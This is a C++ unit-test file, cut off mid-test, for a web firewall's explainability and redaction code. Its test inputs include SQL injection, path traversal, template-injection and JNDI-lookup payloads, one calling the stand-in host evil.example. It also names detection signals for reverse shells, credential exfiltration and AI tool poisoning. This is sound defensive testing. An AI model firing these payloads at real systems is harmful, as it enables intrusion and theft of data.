/**
 * Copyright (c) 2024-2026 Stone Rhino and contributors.
 *
 * MIT License (http://opensource.org/licenses/MIT)
 *
 * Permission is hereby granted, free of charge, to any person obtaining a copy of this software and
 * associated documentation files (the "Software"), to deal in the Software without restriction,
 * including without limitation the rights to use, copy, modify, merge, publish, distribute,
 * sublicense, and/or sell copies of the Software, and to permit persons to whom the Software is
 * furnished to do so, subject to the following conditions:
 *
 * The above copyright notice and this permission notice shall be included in all copies or
 * substantial portions of the Software.
 *
 * THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR IMPLIED, INCLUDING BUT
 * NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY, FITNESS FOR A PARTICULAR PURPOSE AND
 * NONINFRINGEMENT. IN NO EVENT SHALL THE AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM,
 * DAMAGES OR OTHER LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
 * OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE SOFTWARE.
 */
#include <algorithm>
#include <array>
#include <cstdint>
#include <limits>
#include <string>
#include <string_view>
#include <vector>

#include <gtest/gtest.h>

#include "common/auto_canonicalize.h"
#include "common/dlp_scanner.h"
#include "common/explainability.h"
#include "common/l2_semantic_bridge.h"
#include "common/semantic_scorer.h"
#include "common/syntax/syntax_engine.h"
#include "common/tri_engine_decision.h"
#include "engine.h"
#include "rule.h"

namespace Wge {
namespace Common {
namespace {

using namespace Syntax;

// Strict UTF-8 validator: rejects lone continuations, overlong encodings, UTF-16 surrogates,
// codepoints > U+10FFFF, and truncated multi-byte sequences.
bool isValidUtf8(std::string_view sv) {
  size_t i = 0;
  while (i < sv.size()) {
    const unsigned char u = static_cast<unsigned char>(sv[i]);
    if (u < 0x80u) {
      ++i;
    } else {
      const size_t len = explain_detail::validUtf8SeqLen(sv, i);
      if (len == 0) {
        return false;
      }
      i += len;
    }
  }
  return true;
}

// Strict zero-dependency RFC 8259 JSON syntax + UTF-8 validator for unit tests.
class StrictJsonValidator final {
public:
  static bool validate(std::string_view s) {
    if (!isValidUtf8(s)) {
      return false;
    }
    StrictJsonValidator v(s);
    v.skipWs();
    if (!v.parseValue(0)) {
      return false;
    }
    v.skipWs();
    return v.pos_ == v.s_.size();
  }

private:
  explicit StrictJsonValidator(std::string_view s) : s_(s) {}

  void skipWs() {
    while (pos_ < s_.size() &&
           (s_[pos_] == ' ' || s_[pos_] == '\t' || s_[pos_] == '\r' || s_[pos_] == '\n')) {
      ++pos_;
    }
  }

  bool parseValue(int depth) {
    if (depth > 32 || pos_ >= s_.size()) return false;
    const char c = s_[pos_];
    if (c == '{') return parseObject(depth + 1);
    if (c == '[') return parseArray(depth + 1);
    if (c == '"') return parseString();
    if (c == 't') return consume("true");
    if (c == 'f') return consume("false");
    if (c == 'n') return consume("null");
    if (c == '-' || (c >= '0' && c <= '9')) return parseNumber();
    return false;
  }

  bool consume(std::string_view lit) {
    if (s_.substr(pos_, lit.size()) != lit) return false;
    pos_ += lit.size();
    return true;
  }

  bool parseString() {
    if (pos_ >= s_.size() || s_[pos_] != '"') return false;
    ++pos_;
    while (pos_ < s_.size()) {
      const unsigned char u = static_cast<unsigned char>(s_[pos_++]);
      if (u == '"') return true;
      if (u < 0x20u) return false; // Unescaped control character is forbidden by RFC 8259!
      if (u == '\\') {
        if (pos_ >= s_.size()) return false;
        const char esc = s_[pos_++];
        switch (esc) {
        case '"':
        case '\\':
        case '/':
        case 'b':
        case 'f':
        case 'n':
        case 'r':
        case 't':
          break;
        case 'u':
          if (pos_ + 4 > s_.size()) return false;
          for (size_t k = 0; k < 4; ++k) {
            if (!Syntax::detail::isAsciiHex(s_[pos_++])) return false;
          }
          break;
        default:
          return false;
        }
      }
    }
    return false;
  }

  bool parseNumber() {
    if (s_[pos_] == '-') ++pos_;
    if (pos_ >= s_.size()) return false;
    if (s_[pos_] == '0') {
      ++pos_;
    } else if (s_[pos_] >= '1' && s_[pos_] <= '9') {
      while (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') ++pos_;
    } else {
      return false;
    }
    if (pos_ < s_.size() && s_[pos_] == '.') {
      ++pos_;
      if (pos_ >= s_.size() || s_[pos_] < '0' || s_[pos_] > '9') return false;
      while (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') ++pos_;
    }
    if (pos_ < s_.size() && (s_[pos_] == 'e' || s_[pos_] == 'E')) {
      ++pos_;
      if (pos_ < s_.size() && (s_[pos_] == '+' || s_[pos_] == '-')) ++pos_;
      if (pos_ >= s_.size() || s_[pos_] < '0' || s_[pos_] > '9') return false;
      while (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') ++pos_;
    }
    return true;
  }

  bool parseArray(int depth) {
    ++pos_; // '['
    skipWs();
    if (pos_ < s_.size() && s_[pos_] == ']') {
      ++pos_;
      return true;
    }
    while (pos_ < s_.size()) {
      skipWs();
      if (!parseValue(depth)) return false;
      skipWs();
      if (pos_ >= s_.size()) return false;
      if (s_[pos_] == ']') {
        ++pos_;
        return true;
      }
      if (s_[pos_] != ',') return false;
      ++pos_;
    }
    return false;
  }

  bool parseObject(int depth) {
    ++pos_; // '{'
    skipWs();
    if (pos_ < s_.size() && s_[pos_] == '}') {
      ++pos_;
      return true;
    }
    while (pos_ < s_.size()) {
      skipWs();
      if (!parseString()) return false;
      skipWs();
      if (pos_ >= s_.size() || s_[pos_] != ':') return false;
      ++pos_;
      skipWs();
      if (!parseValue(depth)) return false;
      skipWs();
      if (pos_ >= s_.size()) return false;
      if (s_[pos_] == '}') {
        ++pos_;
        return true;
      }
      if (s_[pos_] != ',') return false;
      ++pos_;
    }
    return false;
  }

  std::string_view s_;
  size_t pos_{0};
};

class CountingExplainSink final : public IExplainSink {
public:
  std::vector<ExplainRecord> records;
  void emit(const ExplainRecord& record) noexcept override {
    try {
      records.push_back(record);
    } catch (...) {
    }
  }
};

class MockL2Client final : public IL2SemanticClient {
public:
  L2InspectResponse resp{};
  L2InspectResponse inspect(const L2InspectRequest&, uint32_t) override { return resp; }
};

bool hasCode(const std::vector<std::string_view>& vec, std::string_view target) {
  return std::find(vec.begin(), vec.end(), target) != vec.end();
}

bool hasEvidenceSignal(const ExplainRecord& rec, std::string_view code) {
  for (const auto& e : rec.evidence) {
    if (e.signal_code == code) return true;
  }
  return false;
}

// ============================================================================
// 1. ExplainLevel::Off Zero-Overhead Fast Path & Verbosity Gating
// ============================================================================
TEST(Wave5ExplainOptTest, ExplainLevelOffAndVerbosityGating) {
  FinalInlineVerdict clean_pass;
  clean_pass.action = L2Action::Allow;
  clean_pass.l1_decision.route = TriEngineRoute::PassFast;

  FinalInlineVerdict blocked;
  blocked.action = L2Action::Block;
  blocked.l1_decision.route = TriEngineRoute::BlockHighConfidence;

  FinalInlineVerdict anti_fp_allow;
  anti_fp_allow.action = L2Action::Allow;
  anti_fp_allow.l1_decision.reason_flags = kReasonAntiFpCappedToGray;

  FinalInlineVerdict shadow_audit;
  shadow_audit.action = L2Action::Allow;
  shadow_audit.async_mirror_audit = true;

  // ExplainLevel::Off MUST NEVER emit for any verdict
  EXPECT_FALSE(ExplainBuilder::shouldEmit(ExplainLevel::Off, clean_pass));
  EXPECT_FALSE(ExplainBuilder::shouldEmit(ExplainLevel::Off, blocked));
  EXPECT_FALSE(ExplainBuilder::shouldEmit(ExplainLevel::Off, anti_fp_allow));
  EXPECT_FALSE(ExplainBuilder::shouldEmit(ExplainLevel::Off, shadow_audit));

  // OnBlockOnly emits only on non-Allow
  EXPECT_FALSE(ExplainBuilder::shouldEmit(ExplainLevel::OnBlockOnly, clean_pass));
  EXPECT_FALSE(ExplainBuilder::shouldEmit(ExplainLevel::OnBlockOnly, anti_fp_allow));
  EXPECT_TRUE(ExplainBuilder::shouldEmit(ExplainLevel::OnBlockOnly, blocked));

  // OnGrayOrBlock skips clean PassFast, emits on Block / AntiFP / ShadowAudit
  EXPECT_FALSE(ExplainBuilder::shouldEmit(ExplainLevel::OnGrayOrBlock, clean_pass));
  EXPECT_TRUE(ExplainBuilder::shouldEmit(ExplainLevel::OnGrayOrBlock, blocked));
  EXPECT_TRUE(ExplainBuilder::shouldEmit(ExplainLevel::OnGrayOrBlock, anti_fp_allow));
  EXPECT_TRUE(ExplainBuilder::shouldEmit(ExplainLevel::OnGrayOrBlock, shadow_audit));

  // FullTrace always emits
  EXPECT_TRUE(ExplainBuilder::shouldEmit(ExplainLevel::FullTrace, clean_pass));

  // ExplainableDispatcher with ExplainLevel::Off emits 0 records even on high-confidence attack
  L2GrayZoneDispatcher dispatcher(nullptr);
  CountingExplainSink sink;
  ExplainConfig off_cfg;
  off_cfg.level = ExplainLevel::Off;

  TriEngineInput atk;
  atk.payload = "' UNION SELECT password FROM users--";
  atk.preferred_lang = SyntaxLang::Sql;
  for (int i = 0; i < 64; ++i) {
    auto v = ExplainableDispatcher::adjudicate(dispatcher, atk, off_cfg, &sink, "req-off", "/q", "q");
    EXPECT_EQ(v.action, L2Action::Block);
  }
  EXPECT_TRUE(sink.records.empty());
}

// ============================================================================
// 2. Complete AST Signal & Per-Flag Taxonomy Coverage Across All 11 Languages
// ============================================================================
TEST(Wave5ExplainOptTest, All11LanguagesAstSignalsAndUnemittedFlagsNeverDropped) {
  auto verifyBits = [](SyntaxLang lang, std::initializer_list<uint32_t> bits) {
    for (uint32_t bit : bits) {
      const std::string_view code = explain_detail::signalCodeForAstFlag(lang, bit);
      EXPECT_FALSE(code.empty());
      EXPECT_FALSE(code.ends_with(".signal")) << "Unexpected fallback for lang=" << langName(lang)
                                              << " bit=0x" << std::hex << bit;
    }
  };

  verifyBits(SyntaxLang::Sql,
             {kSqlAstQuoteBreakout, kSqlAstTautology, kSqlAstUnionSelect, kSqlAstStackedQuery,
              kSqlAstSubquery, kSqlAstTimeBlind, kSqlAstErrorBased, kSqlAstSchemaProbe,
              kSqlAstFileIo, kSqlAstOrderGroupHaving, kSqlAstCommentEvasion,
              kSqlAstVersionedComment, kSqlAstDollarQuote, kSqlAstHexOrCharObfuscation,
              kSqlAstBulkExfil, kSqlAstDestructiveDdl});
  verifyBits(SyntaxLang::HtmlJs,
             {kXssAstExecutableTag, kXssAstEventHandler, kXssAstAttrBreakout, kXssAstDangerousUri,
              kXssAstJsBreakout, kXssAstJsSink, kXssAstSvgMathVector, kXssAstMetaStyleVector,
              kXssAstSchemeObfuscation, kXssAstTemplateLiteralExec});
  verifyBits(SyntaxLang::ShellCmd,
             {kCmdAstChainedExec, kCmdAstSubshell, kCmdAstIfsObfuscation, kCmdAstReverseShell,
              kCmdAstSensitiveTarget, kCmdAstEncodedPipeExec});
  verifyBits(SyntaxLang::Template,
             {kSstiAstReflectionChain, kSstiAstCodeExec, kSstiAstArithmeticProbe,
              kSstiAstJavaRuntime});
  verifyBits(SyntaxLang::McpJsonRpc,
             {kMcpAstZeroWidthStego, kMcpAstRoleDelimiterInject, kMcpAstInstructionOverride,
              kMcpAstToolPoisoning, kMcpAstToolArgSsrf, kMcpAstToolArgTraversal,
              kMcpAstCredentialExfil, kMcpAstJsonRpcMethodAbuse});
  verifyBits(SyntaxLang::SsrfUrl,
             {kSsrfAstDangerousScheme, kSsrfAstCloudMetadata, kSsrfAstPrivateOrLoopbackIp,
              kSsrfAstObfuscatedIp, kSsrfAstIpv6Internal, kSsrfAstUserinfoConfusion,
              kSsrfAstInternalHost});
  verifyBits(SyntaxLang::NoSql,
             {kNoSqlAstJsonOperator, kNoSqlAstBracketOperator, kNoSqlAstJsExec,
              kNoSqlAstElasticScript});
  verifyBits(SyntaxLang::Xxe,
             {kXxeAstExternalEntity, kXxeAstParamEntity, kXxeAstExternalDtd,
              kXxeAstEntityExpansion, kXxeAstXinclude, kXxeAstXpathBreakout});
  verifyBits(SyntaxLang::DeserProto,
             {kDeserAstProtoPollution, kDeserAstJavaGadget, kDeserAstPhpObject,
              kDeserAstYamlPickle});
  verifyBits(SyntaxLang::ProtocolAbuse,
             {kProtoAstCrlfSplitting, kProtoAstGraphqlIntrospection, kProtoAstGraphqlDeepNest,
              kProtoAstGraphqlAliasBatch, kProtoAstJwtAlgNone, kProtoAstJwtHeaderAbuse});

  // Per-flag taxonomy accuracy matches signal_dictionary_v1.json
  EXPECT_EQ(explain_detail::taxonomyForAstFlag(SyntaxLang::McpJsonRpc, kMcpAstToolArgSsrf).cwe_id,
            918u);
  EXPECT_EQ(
      explain_detail::taxonomyForAstFlag(SyntaxLang::McpJsonRpc, kMcpAstToolArgTraversal).cwe_id,
      22u);
  EXPECT_EQ(
      explain_detail::taxonomyForAstFlag(SyntaxLang::DeserProto, kDeserAstProtoPollution).cwe_id,
      1321u);
  EXPECT_EQ(explain_detail::taxonomyForAstFlag(SyntaxLang::Xxe, kXxeAstEntityExpansion).cwe_id,
            776u);
  EXPECT_EQ(explain_detail::taxonomyForAstFlag(SyntaxLang::Xxe, kXxeAstXpathBreakout).cwe_id, 643u);
  EXPECT_EQ(explain_detail::taxonomyForAstFlag(SyntaxLang::ProtocolAbuse, kProtoAstJwtAlgNone).cwe_id,
            347u);
  EXPECT_EQ(
      explain_detail::taxonomyForAstFlag(SyntaxLang::ProtocolAbuse, kProtoAstGraphqlDeepNest).cwe_id,
      400u);

  // Lexer-level SQL flags (OR'd into ast_flags without calling addFlag) MUST NOT be dropped!
  TriEngineInput in;
  in.payload = "1'/*!50000UNION*/SELECT/**/CHAR(65)--";
  in.preferred_lang = SyntaxLang::Sql;
  FinalInlineVerdict fv;
  fv.l1_decision = TriEngineDecisionMatrix::evaluate(in);
  fv.action = L2Action::Block;

  ExplainConfig ecfg;
  ecfg.level = ExplainLevel::FullTrace;
  auto rec = ExplainBuilder::build(in, fv, ecfg, "req-sql-lex", "/search", "q");
  EXPECT_TRUE(hasEvidenceSignal(rec, "sql.ast.versioned_comment"));
  EXPECT_TRUE(hasCode(rec.evasion_codes, "evasion.mysql_versioned_comment"));
  const std::string js = ExplainSerializer::toJson(rec, 4096);
  EXPECT_TRUE(StrictJsonValidator::validate(js));
  EXPECT_NE(js.find("\"syntax_lang\":\"sql\""), std::string::npos);
  EXPECT_NE(js.find("\"syntax_context\":\"breakout\""), std::string::npos);
}

// ============================================================================
// 3. AutoCanonicalize Flags (DepthLimitHit, MultiLayer, NullStripped, UnicodeUrl)
// ============================================================================
TEST(Wave5ExplainOptTest, AutoCanonicalizeDepthLimitNullAndMultiLayerForensics) {
  ExplainConfig ecfg;
  ecfg.level = ExplainLevel::FullTrace;

  // A) 7-layer nested URL encoding bomb hits AutoCanonicalize max_depth=5
  {
    L2GrayZoneDispatcher disp(nullptr);
    TriEngineInput bomb;
    bomb.payload = "%25252525252527%25252525252520OR%252525252525201%2525252525253D1--";
    auto fv = disp.adjudicate(bomb, "req-bomb", "/api/items", "filter");
    auto rec = ExplainBuilder::build(bomb, fv, ecfg, "req-bomb", "/api/items", "filter");

    EXPECT_NE(rec.canonicalize_flags & kCanonicalizeFlagDepthLimitHit, 0u);
    EXPECT_NE(rec.canonicalize_flags & kCanonicalizeFlagMultiLayer, 0u);
    EXPECT_TRUE(hasCode(rec.evasion_codes, "evasion.encoding_depth_limit"));
    EXPECT_TRUE(hasCode(rec.evasion_codes, "evasion.multi_layer_encoding"));
    EXPECT_TRUE(hasEvidenceSignal(rec, "canonicalize.depth_limit_hit"));
    EXPECT_TRUE(hasCode(rec.remediation_hint_codes, "hint.review_multi_layer_evasion"));

    const std::string js = ExplainSerializer::toJson(rec, 4096);
    EXPECT_TRUE(StrictJsonValidator::validate(js));
    EXPECT_NE(js.find("canonicalize.depth_limit_hit"), std::string::npos);
    EXPECT_NE(js.find("evasion.encoding_depth_limit"), std::string::npos);
  }

  // A2) Standard 2-layer encoding sets MultiLayer but MUST NOT falsely set DepthLimitHit
  {
    TriEngineInput two_layer;
    two_layer.payload = "%2527%2520UNION%2520SELECT%25201--";
    two_layer.preferred_lang = SyntaxLang::Sql;
    FinalInlineVerdict fv;
    fv.l1_decision = TriEngineDecisionMatrix::evaluate(two_layer);
    fv.action = L2Action::Block;
    auto rec = ExplainBuilder::build(two_layer, fv, ecfg, "req-2layer", "/search", "q");
    EXPECT_NE(rec.canonicalize_flags & kCanonicalizeFlagMultiLayer, 0u);
    EXPECT_EQ(rec.canonicalize_flags & kCanonicalizeFlagDepthLimitHit, 0u);
    EXPECT_TRUE(hasCode(rec.evasion_codes, "evasion.multi_layer_encoding"));
    EXPECT_FALSE(hasCode(rec.evasion_codes, "evasion.encoding_depth_limit"));
  }

  // B) Embedded NUL-byte + %uXXXX Unicode URL encoding
  {
    TriEngineInput nul_in;
    nul_in.payload = "..%u002f..%u002f..%u002fetc%u002fpasswd%00.jpg";
    FinalInlineVerdict fv;
    fv.l1_decision = TriEngineDecisionMatrix::evaluate(nul_in);
    fv.action = L2Action::Block;

    auto rec = ExplainBuilder::build(nul_in, fv, ecfg, "req-nul", "/files", "path");
    EXPECT_NE(rec.canonicalize_flags & kCanonicalizeFlagNullStripped, 0u);
    EXPECT_NE(rec.canonicalize_flags & kCanonicalizeFlagUnicodeUrlDecoded, 0u);
    EXPECT_TRUE(hasCode(rec.evasion_codes, "evasion.null_byte_injection"));
    EXPECT_TRUE(hasCode(rec.evasion_codes, "evasion.unicode_url_encoding"));
    // L1 PathTraversal signals MUST be exported (never silently dropped!)
    EXPECT_TRUE(hasEvidenceSignal(rec, "l1.path.traversal") ||
                hasEvidenceSignal(rec, "l1.path.deep_traversal"));
    EXPECT_TRUE(hasEvidenceSignal(rec, "l1.path.sensitive_target"));
    EXPECT_TRUE(hasEvidenceSignal(rec, "l1.path.null_byte"));

    const std::string js = ExplainSerializer::toJson(rec, 4096);
    EXPECT_TRUE(StrictJsonValidator::validate(js));
    EXPECT_NE(js.find("\"l1_top\":\"lfi\""), std::string::npos);
  }
}

// ============================================================================
// 4. SemanticScorer Signals & All DecisionMatrix Flags/Actions Never Dropped
// ============================================================================
TEST(Wave5ExplainOptTest, SemanticSignalsAndAllDecisionActionsComplete) {
  // All 30 L1 SemanticScorer signal bits map to explicit non-fallback signal codes
  for (uint32_t b = 0; b < 9; ++b) {
    EXPECT_FALSE(explain_detail::signalCodeForSemanticFlag(ThreatCategory::Sqli, 1u << b)
                     .ends_with(".signal"));
  }
  for (uint32_t b = 0; b < 8; ++b) {
    EXPECT_FALSE(explain_detail::signalCodeForSemanticFlag(ThreatCategory::Xss, 1u << b)
                     .ends_with(".signal"));
  }
  for (uint32_t b = 0; b < 7; ++b) {
    EXPECT_FALSE(explain_detail::signalCodeForSemanticFlag(ThreatCategory::CmdInjection, 1u << b)
                     .ends_with(".signal"));
  }
  for (uint32_t b = 0; b < 6; ++b) {
    EXPECT_FALSE(explain_detail::signalCodeForSemanticFlag(ThreatCategory::PathTraversal, 1u << b)
                     .ends_with(".signal"));
  }

  ExplainConfig ecfg;
  ecfg.level = ExplainLevel::FullTrace;

  // Tier-0 ContractViolation emits contract.field_violation evidence
  {
    TriEngineInput in;
    in.payload = "not-an-int";
    in.field_type = FieldType::Int64;
    in.contract_verdict = ContractVerdict::BlockViolation;
    FinalInlineVerdict fv;
    fv.l1_decision = TriEngineDecisionMatrix::evaluate(in);
    fv.action = L2Action::Block;
    auto rec = ExplainBuilder::build(in, fv, ecfg, "req-c", "/orders", "qty");
    EXPECT_EQ(rec.primary_reason_code, "block.contract_violation");
    EXPECT_TRUE(hasEvidenceSignal(rec, "contract.field_violation"));
  }

  // Tier-1 CVE in shadow_mode -> audit.shadow_mode (NOT block.tier1_cve when action == Allow!)
  {
    TriEngineInput in;
    in.payload = "${jndi:ldap://evil.example/a}";
    in.tier1_cve_hit = true;
    in.shadow_mode = true;
    L2GrayZoneDispatcher disp(nullptr);
    auto fv = disp.adjudicate(in, "req-cve-shadow", "/login", "ua");
    EXPECT_EQ(fv.action, L2Action::Allow);
    auto rec = ExplainBuilder::build(in, fv, ecfg, "req-cve-shadow", "/login", "ua");
    EXPECT_EQ(rec.primary_reason_code, "audit.shadow_mode");
    EXPECT_TRUE(hasEvidenceSignal(rec, "tier1.cve.virtual_patch"));
  }

  // Session error_oracle_count >= 2 triggers kReasonSessionBehavior AND hint.escalate_session_block
  {
    TriEngineInput in;
    in.payload = "normal_id";
    in.session.error_oracle_count = 3;
    FinalInlineVerdict fv;
    fv.l1_decision = TriEngineDecisionMatrix::evaluate(in);
    fv.action = L2Action::Allow;
    auto rec = ExplainBuilder::build(in, fv, ecfg, "req-sess", "/items", "id");
    EXPECT_NE(rec.reason_flags & kReasonSessionBehavior, 0u);
    EXPECT_TRUE(hasCode(rec.remediation_hint_codes, "hint.escalate_session_block"));
    EXPECT_TRUE(hasEvidenceSignal(rec, "session.behavior.risk_boost"));
  }

  // L2Action::Challenge & L2Action::Redact map to dedicated primary_reason_codes (not allow.clean)
  {
    TriEngineInput in;
    in.payload = "{{7*7}}";
    MockL2Client l2;
    l2.resp = L2InspectResponse{L2CallStatus::Ok, L2Action::Challenge, 0.65f, 1200, "ssti"};
    L2GrayZoneDispatcher disp(&l2);
    auto fv = disp.adjudicate(in, "req-ch", "/render", "t");
    EXPECT_EQ(fv.action, L2Action::Challenge);
    auto rec = ExplainBuilder::build(in, fv, ecfg, "req-ch", "/render", "t");
    EXPECT_EQ(rec.primary_reason_code, "challenge.l2_confirmed");

    FinalInlineVerdict red_fv = fv;
    red_fv.action = L2Action::Redact;
    auto rec_red = ExplainBuilder::build(in, red_fv, ecfg, "req-red", "/render", "t");
    EXPECT_EQ(rec_red.primary_reason_code, "redact.dlp_or_l2");
  }
}

// ============================================================================
// 5. RedactionPlan Byte-Exactness, Overlapping DLP Spans & Multi-Byte UTF-8 Safety
// ============================================================================
TEST(Wave5ExplainOptTest, RedactionPlanOverlappingDlpAndUtf8BoundarySafety) {
  // Overlapping DLP spans: `password=AKIAIOSFODNN7EXAMPLE` triggers BOTH SECRET and AWS_KEY,
  // surrounded by 3-byte CJK and 4-byte emoji characters, plus CN ID and Luhn CC.
  const std::string payload =
      "前导中文🚀测试备注数据_padding_中文字符_"
      "password=AKIAIOSFODNN7EXAMPLE&id=11010519491231002X&cc=4532015112830366"
      "&q=' UNION SELECT password FROM users--后缀中文🔒结束";

  TriEngineInput in;
  in.payload = payload;
  in.preferred_lang = SyntaxLang::Sql;
  FinalInlineVerdict fv;
  fv.l1_decision = TriEngineDecisionMatrix::evaluate(in);
  fv.action = L2Action::Block;

  ExplainConfig ecfg;
  ecfg.level = ExplainLevel::FullTrace;
  ecfg.redact_sensitive_spans = true;
  ecfg.max_snippet_bytes = 64; // Tight snippet cap to stress UTF-8 boundary truncation!

  auto rec = ExplainBuilder::build(in, fv, ecfg, "req-utf8-dlp", "/api/中文", "q");
  EXPECT_TRUE(rec.redacted);
  ASSERT_FALSE(rec.evidence.empty());

  const std::string js = ExplainSerializer::toJson(rec, 4096);
  EXPECT_TRUE(StrictJsonValidator::validate(js));

  // ZERO raw secret leakage anywhere
  EXPECT_EQ(js.find("AKIAIOSFODNN7EXAMPLE"), std::string::npos);
  EXPECT_EQ(js.find("11010519491231002X"), std::string::npos);
  EXPECT_EQ(js.find("4532015112830366"), std::string::npos);

  // Every snippet & lineage preview MUST be strictly valid UTF-8 (zero split codepoints)
  for (const auto& ev : rec.evidence) {
    EXPECT_TRUE(isValidUtf8(ev.snippet_redacted)) << "Split UTF-8 in snippet";
    EXPECT_LE(ev.snippet_redacted.size(), ecfg.max_snippet_bytes);
  }
  for (const auto& st : rec.decode_lineage) {
    EXPECT_TRUE(isValidUtf8(st.preview_redacted)) << "Split UTF-8 in lineage preview";
  }

  // Direct unit check on mapOffsetToRedacted with overlapping merged spans & snap_end
  RedactionPlan plan;
  plan.addSpan(10, 30, "SECRET", 15, "[REDACTED:SECRET]");  // len 17
  plan.addSpan(20, 40, "AWS_KEY", 15, "[REDACTED:AWS_KEY]"); // overlaps [10,30) -> merged [10,40)
  const std::string raw(60, 'x');
  const RedactionResult rr = plan.applyStatic(raw);
  ASSERT_EQ(rr.merged_spans.size(), 1u);
  EXPECT_EQ(rr.merged_spans[0].start, 10u);
  EXPECT_EQ(rr.merged_spans[0].end, 40u);
  const size_t repl_len = rr.merged_spans[0].replacement.size();
  EXPECT_EQ(rr.output.size(), 60u - 30u + repl_len);

  // Before merged span -> unchanged
  EXPECT_EQ(explain_detail::mapOffsetToRedacted(5, rr.merged_spans, rr.output.size(), false), 5u);
  // Inside merged span -> start snaps to span start (10), end snaps to end of replacement (10+repl)
  EXPECT_EQ(explain_detail::mapOffsetToRedacted(15, rr.merged_spans, rr.output.size(), false), 10u);
  EXPECT_EQ(explain_detail::mapOffsetToRedacted(25, rr.merged_spans, rr.output.size(), true),
            10u + repl_len);
  // After merged span -> shifted by exact byte delta
  EXPECT_EQ(explain_detail::mapOffsetToRedacted(45, rr.merged_spans, rr.output.size(), false),
            45u - 30u + repl_len);
}

// ============================================================================
// 6. Tight-Budget Serialization & Hostile Control/NUL/Non-UTF-8 Byte Safety
// ============================================================================
TEST(Wave5ExplainOptTest, TightBudgetAndHostileNonUtf8ValidJsonGuarantee) {
  TriEngineInput in;
  in.payload = "%2527%2520UNION%2520SELECT%25201%252C2--&ak=AKIAIOSFODNN7EXAMPLE";
  in.preferred_lang = SyntaxLang::Sql;
  FinalInlineVerdict fv;
  fv.l1_decision = TriEngineDecisionMatrix::evaluate(in);
  fv.action = L2Action::Block;

  ExplainConfig ecfg;
  ecfg.level = ExplainLevel::FullTrace;
  auto rec = ExplainBuilder::build(in, fv, ecfg, "req-hostile", "/api/v1/test", "q");

  // Inject hostile bytes: NUL, control chars, quotes, backslashes, invalid UTF-8 sequences
  // (lone continuation 0x80, 0xFF, overlong 0xC0 0xAF, surrogate 0xED 0xA0 0x80, truncated 0xE4 0xB8)
  // AND valid UTF-8 ("中文🚀") AND NaN/Inf floats!
  std::string hostile;
  hostile.append("ok\"\\");
  hostile.push_back('\0');
  hostile.append("\x01\x07\x08\x0c\n\r\t\x1f\x7f");
  hostile.append("\x80\xff\xc0\xaf\xed\xa0\x80\xe4\xb8");
  hostile.append("中文🚀");
  hostile.append(200, '\x02');

  rec.request_id = hostile;
  rec.route_id = hostile;
  rec.field_name = hostile;
  rec.cross_matrix.l2_malicious_prob = std::numeric_limits<float>::infinity();
  if (!rec.evidence.empty()) {
    rec.evidence[0].snippet_redacted = hostile;
  }
  if (!rec.decode_lineage.empty()) {
    rec.decode_lineage[0].preview_redacted = hostile;
  }

  // Test across a dense sweep of tight & large byte budgets (including < 2, < 64, minimal, partial,
  // standard 4096, and > 4096 heap path!)
  static constexpr std::array<size_t, 18> kBudgets = {
      0, 1, 2, 16, 63, 64, 96, 128, 160, 200, 320, 512, 768, 1024, 1500, 2048, 4096, 8192};
  for (size_t cap : kBudgets) {
    const std::string js = ExplainSerializer::toJson(rec, cap);
    EXPECT_LE(js.size(), cap) << "Exceeded max_bytes=" << cap;
    if (cap >= 2) {
      EXPECT_TRUE(StrictJsonValidator::validate(js))
          << "Invalid RFC 8259 / UTF-8 JSON at max_bytes=" << cap << " output=" << js;
      EXPECT_EQ(js.find("inf"), std::string::npos);
      EXPECT_EQ(js.find("Inf"), std::string::npos);
      EXPECT_EQ(js.find("nan"), std::string::npos);
    } else {
      EXPECT_TRUE(js.empty());
    }
  }

  // Verify valid UTF-8 characters survived intact while invalid bytes were escaped as \u00xx
  const std::string full_js = ExplainSerializer::toJson(rec, 4096);
  EXPECT_NE(full_js.find("中文🚀"), std::string::npos);
  EXPECT_NE(full_js.find("\\u0000"), std::string::npos);
  EXPECT_NE(full_js.find("\\u00ff"), std::string::npos);
  EXPECT_NE(full_js.find("\\u00c0\\u00af"), std::string::npos);
}

// ============================================================================
// 7. Exact Score Ledger Accounting, Counterfactual Replay, >2KB Offsets, >64 Decoy DLP
// ============================================================================
TEST(Wave5ExplainOptTest, ExactLedgerSumCounterfactualsLargeOffsetsAndDecoyDlpSafety) {
  ExplainConfig ecfg;
  ecfg.level = ExplainLevel::FullTrace;
  ecfg.redact_sensitive_spans = true;

  auto checkLedgerInvariant = [&](const TriEngineInput& in, const FinalInlineVerdict& fv,
                                  const TriEngineConfig& tcfg = {}, uint64_t rule_id = 0) {
    auto rec = ExplainBuilder::build(in, fv, ecfg, "req-inv", "/api/v1/test", "q", "http", rule_id,
                                     10, tcfg);
    EXPECT_TRUE(rec.fusion.replay_consistent);
    int sum = 0;
    for (const auto& sc : rec.score_ledger) {
      sum += sc.weighted_delta;
      if (sc.source == LedgerSource::Tier4L2Model) {
        EXPECT_EQ(sc.weighted_delta, 0);
      }
    }
    EXPECT_EQ(sum, static_cast<int>(rec.l1_fused_score));
    const std::string js = ExplainSerializer::toJson(rec, 4096);
    EXPECT_TRUE(StrictJsonValidator::validate(js));
    EXPECT_NE(js.find("\"replay_ok\":true"), std::string::npos);
    return rec;
  };

  // A) AST breakout short-circuit (score 100) + higher rule score override
  {
    TriEngineInput in;
    in.payload = "' UNION SELECT password FROM users--";
    in.preferred_lang = SyntaxLang::Sql;
    in.rule_anomaly_score = 100;
    FinalInlineVerdict fv;
    fv.l1_decision = TriEngineDecisionMatrix::evaluate(in);
    fv.action = L2Action::Block;
    auto rec = checkLedgerInvariant(in, fv, {}, 942100);
    for (const auto& ev : rec.evidence) {
      if (ev.source == LedgerSource::Tier2SyntaxAst) {
        EXPECT_EQ(ev.rule_id, 0u);
      }
    }
  }

  // B) SuspiciousExpr + Session boost counterfactual flip
  {
    TriEngineInput in;
    in.payload = "{{7*7}}";
    in.session.probing_events_60s = 5;
    in.session.error_oracle_count = 3;
    FinalInlineVerdict fv;
